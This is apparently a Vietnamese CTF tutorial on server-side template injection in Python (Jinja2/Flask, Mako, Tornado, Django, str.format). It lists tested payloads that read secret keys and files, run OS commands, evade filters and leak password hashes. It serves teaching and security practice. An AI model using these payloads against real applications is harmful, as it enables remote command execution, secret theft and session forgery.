# SSTI trong Python

Python là "sân nhà" của SSTI trong CTF, đặc biệt là Jinja2 đi kèm Flask. Phần lớn bài SSTI bạn gặp sẽ rơi vào trang này.

> **Đã chạy thử** mọi payload trong trang trên Python 3.12 với Jinja2 3.1 (trong Flask), Mako, Tornado, Django 6.1. Riêng một payload Django ghi rõ "chưa thử".

## Mục lục

- [Jinja2](#jinja2)
  - [Đọc cấu hình và biến](#đọc-cấu-hình-và-biến)
  - [Từ biểu thức tới Python: vì sao payload chạy được](#từ-biểu-thức-tới-python-vì-sao-payload-chạy-được)
  - [Chạy lệnh và đọc tệp](#chạy-lệnh-và-đọc-tệp)
  - [Đi đường vòng qua \_\_subclasses\_\_](#đi-đường-vòng-qua-__subclasses__)
  - [Vượt bộ lọc trong Jinja2](#vượt-bộ-lọc-trong-jinja2)
  - [Jinja2 không hiện kết quả](#jinja2-không-hiện-kết-quả)
- [Mako](#mako)
- [Tornado](#tornado)
- [Django](#django)
- [Chuỗi format của Python](#chuỗi-format-của-python)

## Jinja2

Nhận diện: `{{7*7}}` ra `49`, `{{7*'7'}}` ra `7777777`, `{{self}}` ra `<TemplateReference None>`.

### Đọc cấu hình và biến

Trước khi nghĩ tới chạy lệnh, hãy xem template đang có gì trong tay. Rất nhiều bài để flag ngay trong cấu hình:

```text
{{config}}                                   toàn bộ cấu hình Flask
{{config.SECRET_KEY}}                        khoá ký cookie phiên
{{self._TemplateReference__context}}        mọi biến template nhìn thấy
{{url_for.__globals__.current_app.config}}   cấu hình, khi chữ config bị chặn
{{request.environ}}                          môi trường của request
{{lipsum.__globals__.os.environ}}            biến môi trường của tiến trình
```

Có `SECRET_KEY` rồi, bạn ký được cookie phiên Flask tuỳ ý bằng `flask-unsign`, xem [JWT: cookie có chữ ký](../JWT/README.md#cookie-có-chữ-ký-nhưng-không-phải-jwt).

### Từ biểu thức tới Python: vì sao payload chạy được

Jinja2 cho phép truy cập thuộc tính của đối tượng, kể cả các thuộc tính "ẩn" có hai dấu gạch dưới. Ý tưởng chung của mọi payload:

1. Tìm **một hàm Python bất kỳ** mà template nhìn thấy. Jinja2 có sẵn `lipsum`, `cycler`, `joiner`, `namespace`. Flask thêm `url_for`, `get_flashed_messages`, `config`, `request`.
2. Mọi hàm Python đều có `__globals__`: từ điển các biến toàn cục của **module chứa hàm đó**.
3. Module nào đã `import os` thì trong `__globals__` có sẵn `os`. Không có `os` thì vẫn còn `__builtins__`, trong đó có `open` và `__import__`.

Ví dụ `lipsum` nằm trong module `jinja2.utils`, module này có `import os`, nên `lipsum.__globals__.os` chính là module `os`.

### Chạy lệnh và đọc tệp

```text
{{lipsum.__globals__.os.popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}
{{namespace.__init__.__globals__.os.popen('id').read()}}
{{url_for.__globals__.os.popen('id').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

Đọc tệp không cần chạy lệnh:

```text
{{lipsum.__globals__.__builtins__.open('/flag').read()}}
{{get_flashed_messages.__globals__.__builtins__.open('/flag').read()}}
```

`cycler`, `joiner`, `namespace` là **lớp** chứ không phải hàm, nên phải đi qua `__init__` (một hàm) rồi mới tới `__globals__`.

### Đi đường vòng qua \_\_subclasses\_\_

Khi mọi tên như `lipsum`, `config`, `request` đều bị chặn, bạn vẫn đi được từ một chuỗi rỗng:

```text
{{''.__class__.__mro__[1].__subclasses__()}}
```

`''.__class__` là `str`, `__mro__[1]` là `object`, và `object.__subclasses__()` liệt kê **mọi lớp** đang có trong chương trình (hơn 500 lớp). Trong đó có những lớp hữu ích như `subprocess.Popen` hay `os._wrap_close`. Thay vì đếm vị trí, dùng vòng lặp để tìm theo tên:

```text
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__=='_wrap_close' %}{{c.__init__.__globals__['popen']('id').read()}}{% endif %}{% endfor %}

{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__=='Popen' %}{{c('id',shell=True,stdout=-1).communicate()[0]}}{% endif %}{% endfor %}
```

Vị trí của mỗi lớp thay đổi theo phiên bản Python và thư viện, nên payload chép kiểu `__subclasses__()[132]` từ bài khác thường không chạy trên bài của bạn. Vòng lặp theo tên thì luôn đúng.

### Vượt bộ lọc trong Jinja2

Mọi dòng trong bảng đều đã chạy thử:

| Bị chặn | Payload |
|---|---|
| Dấu chấm `.` | `{{lipsum\|attr('__globals__')\|attr('__getitem__')('os')\|attr('popen')('id')\|attr('read')()}}` |
| Dấu chấm `.` | `{{lipsum['__globals__']['os']['popen']('id')['read']()}}` |
| Dấu gạch dưới `_` | `{{(lipsum\|attr('\x5f\x5fglobals\x5f\x5f')).os.popen('id').read()}}` |
| Dấu gạch dưới `_` | `'_'` hoặc `'\137'` thay cho `'\x5f'` |
| Dấu gạch dưới `_` | `{{(lipsum\|attr(('%c%c'\|format(95,95))~'globals'~('%c%c'\|format(95,95)))).os.popen('id').read()}}` |
| `_` và nhiều từ khoá | `{{(lipsum\|attr(request.args.g)).os.popen(request.args.c).read()}}` kèm URL `?g=__globals__&c=id` |
| Dấu nháy | `{{(lipsum\|attr(dict(__glo=1,bals__=1)\|join)).os.popen(dict(id=1)\|join).read()}}` |
| Dấu nháy | `{{lipsum.__globals__.os.popen(request.args.c).read()}}` kèm `?c=cat /flag` |
| Chữ `os` | `{{lipsum.__globals__.__builtins__.__import__('o'~'s').popen('id').read()}}` |
| `{{` và `}}` | `{% print(lipsum.__globals__.os.popen('id').read()) %}` |
| `{{` và `}}` | `{% set x=lipsum.__globals__.os.popen('id').read() %}` rồi in `x` ở chỗ khác, hoặc dùng `{% if %}` để hỏi đúng/sai |
| Mọi chữ dài | Tất cả các ý trên kết hợp với nhau |

Giải thích vài mẹo:

- `|attr('x')` là bộ lọc của Jinja2, tương đương `.x`. Vì tên thuộc tính lúc này là **một chuỗi**, bạn có thể biến đổi chuỗi đó tuỳ ý (escape, ghép, lấy từ URL).
- `'\x5f'`, `'_'`, `'\137'` đều là dấu `_` viết theo ba cách escape khác nhau (hex, Unicode, bát phân) trong chuỗi của Jinja2.
- `dict(__glo=1,bals__=1)|join` tạo từ điển có hai khoá `__glo` và `bals__`, rồi `join` nối **tên các khoá** lại thành `__globals__`. Không cần một dấu nháy nào.
- `~` là phép nối chuỗi của Jinja2, nên `'o'~'s'` là `os`.
- `request.args.c` lấy chuỗi từ tham số URL. Bộ lọc thường chỉ kiểm tra template, không kiểm tra các tham số khác.

### Jinja2 không hiện kết quả

Hỏi đúng/sai:

```text
{% if config.SECRET_KEY[0]=='k' %}YES{% endif %}
{% if lipsum.__globals__.__builtins__.open('/flag').read()[0]=='F' %}YES{% endif %}
```

Ép lỗi chứa nội dung tệp (khi trang in thông báo lỗi):

```text
{{lipsum.__globals__.__builtins__.int(lipsum.__globals__.__builtins__.open('/flag').read())}}
```

Lỗi trả về: `invalid literal for int() with base 10: 'FLAG{...}'`.

## Mako

Mako dịch template thẳng thành mã Python, không có lớp bảo vệ nào, nên chỉ cần tính được biểu thức là chạy được mọi thứ.

Nhận diện: `${7*7}` ra `49`, `${7*'7'}` ra `7777777`.

```text
${__import__('os').popen('id').read()}
<% import os %>${os.popen('id').read()}
${self.module.cache.util.os.popen('id').read()}
${open('/flag').read()}
```

Thẻ `<% ... %>` chứa mã Python nguyên văn. Dòng thứ ba hữu ích khi chữ `import` bị chặn: nó đi qua các module mà Mako đã nạp sẵn.

## Tornado

Template của Tornado cũng cho phép biểu thức Python đầy đủ và cả lệnh `import`.

Nhận diện: `{{7*7}}` ra `49`, `{{7*'7'}}` ra `7777777`, nhưng `{{self}}` lỗi (khác Jinja2).

```text
{{__import__('os').popen('id').read()}}
{% import os %}{{os.popen('id').read()}}
{{open('/flag').read()}}
```

**Khi dữ liệu của bạn nằm sẵn bên trong `{{ }}`.** Một số tính năng cho bạn chọn "hiển thị thuộc tính nào", ví dụ template là `{{ user.name }}` và bạn điều khiển phần `user.name`. Khi đó bạn phải **đóng `}}` trước**, rồi mới mở thẻ mới:

```text
user.name}}{% import os %}{{os.popen('id').read()
```

Template trở thành `{{ user.name}}{% import os %}{{os.popen('id').read() }}`: hai dấu `}}` cuối của template gốc vừa khít đóng biểu thức của bạn. Đã kiểm thử, trang in ra tên người dùng nối liền với kết quả lệnh `id`.

## Django

Template của Django được thiết kế an toàn hơn hẳn: không có phép tính, không gọi được hàm có tham số, không truy cập được thuộc tính bắt đầu bằng `_`. Bạn gần như không thể chạy lệnh, nhưng vẫn có thể **đọc dữ liệu nhạy cảm**.

Nhận diện: `{{7*7}}` gây lỗi `Could not parse the remainder: '*7' from '7*7'`, còn `{{7|add:7}}` ra `14`.

```text
{{messages.storages.0.signer.key}}
{% debug %}
{{settings.SECRET_KEY}}
```

- **Dòng đầu** lấy được `SECRET_KEY` qua hệ thống thông báo (`messages`) của Django, chỉ cần ứng dụng bật tính năng này (mặc định là bật). Kiểm thử trên Django 6.1 cho ra `b'django.http.cookieskhoa-bi-mat'`: phần đứng sau `django.http.cookies` mới là `SECRET_KEY`.
- **`{% debug %}`** in toàn bộ biến của template, nhưng **chỉ khi `DEBUG=True`**. Tắt `DEBUG` thì nó không in gì cả (đã kiểm thử).
- `{{settings.SECRET_KEY}}` chỉ chạy khi lập trình viên lỡ truyền `settings` vào template.

Có `SECRET_KEY` rồi thì bạn ký được cookie và dữ liệu do Django ký. Nếu ứng dụng cũ còn dùng bộ tuần tự hoá pickle cho phiên, giả được cookie nghĩa là chạy được mã, xem [Insecure Deserialization](../Insecure-Deserialization/README.md).

Khi ứng dụng có trang quản trị của Django, payload sau đọc nhật ký quản trị, kèm băm mật khẩu của người dùng (chưa thử):

```text
{% load log %}{% get_admin_log 10 as log %}{% for e in log %}{{e.user.get_username}}:{{e.user.password}} {% endfor %}
```

## Chuỗi format của Python

Không phải template engine nhưng lỗi giống hệt: ứng dụng đưa dữ liệu của bạn vào **chính chuỗi định dạng** của `str.format()`:

```python
SECRET = "FLAG{...}"
class User: ...
loi_chao = request.args["mau"]                 # ví dụ: "Xin chào {user.name}"
print(loi_chao.format(user=nguoi_dung))
```

Cú pháp `{user.name}` cho phép đi theo thuộc tính và chỉ số, nên bạn đi tới biến toàn cục giống như với Jinja2:

```text
{user.__init__.__globals__[SECRET]}
{user.__class__.__init__.__globals__}
{user.__init__.__globals__[app].secret_key}
```

Dòng thứ hai in ra **toàn bộ** biến toàn cục của module, rất tiện để tìm tên biến chứa flag. Giới hạn của kiểu lỗi này: bạn chỉ **đọc** được (không gọi được hàm), nên không chạy lệnh trực tiếp được.
